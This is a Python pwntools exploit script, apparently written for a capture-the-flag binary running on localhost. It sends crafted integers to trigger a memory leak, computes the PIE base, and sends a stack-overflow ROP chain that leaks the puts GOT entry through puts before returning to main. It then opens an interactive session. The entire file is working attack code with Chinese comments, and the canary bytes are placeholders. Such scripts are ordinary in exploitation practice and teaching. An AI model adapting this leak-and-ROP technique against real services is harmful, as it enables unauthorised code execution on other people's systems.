#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'

HOST = '127.0.0.1'
PORT = 38276

def exploit():
    p = remote(HOST, PORT)
    p.recvuntil(b'> ')
    
    var1 = 8
    var2 = 0xFFFFFFFFFFFFFFF8
    
    p.sendline(str(var1).encode())
    p.recvuntil(b'> ')
    p.sendline(str(var2).encode())
    p.recvuntil(b'> ')
    
    p.send(b'A' * 8)
    p.recvuntil(b'\xe3\x80\x8c')
    leaked = p.recvuntil(b'\xe3\x80\x8d', drop=True)
    
    pie_leak = u64(leaked[8:14].ljust(8, b'\x00'))
    pie_base = pie_leak - 0x1390
    log.success(f"PIE base: {hex(pie_base)}")
    
    pop_rdi = pie_base + 0x12ac
    puts_plt = pie_base + 0x1100
    puts_got = pie_base + 0x3f88
    main = pie_base + 0x15a8
    ret = pop_rdi + 1  # ret gadget
    
    p.recvuntil(b'> ')
    
    # 构造payload
    payload = b'B' * 40     # buf
    payload += b'C' * 8     # canary
    payload += b'D' * 8     # rbp
    payload += p64(ret)     # stack alignment
    payload += p64(pop_rdi)
    payload += p64(puts_got)
    payload += p64(puts_plt)
    payload += p64(main)
    
    log.info(f"Sending {len(payload)} bytes")
    p.send(payload)
    
    # 直接接收所有然后打印
    sleep(1)
    data = p.recv(timeout=2)
    log.info(f"Raw data: {data}")
    log.info(f"Hex: {data.hex()}")
    
    p.interactive()

if __name__ == '__main__':
    exploit()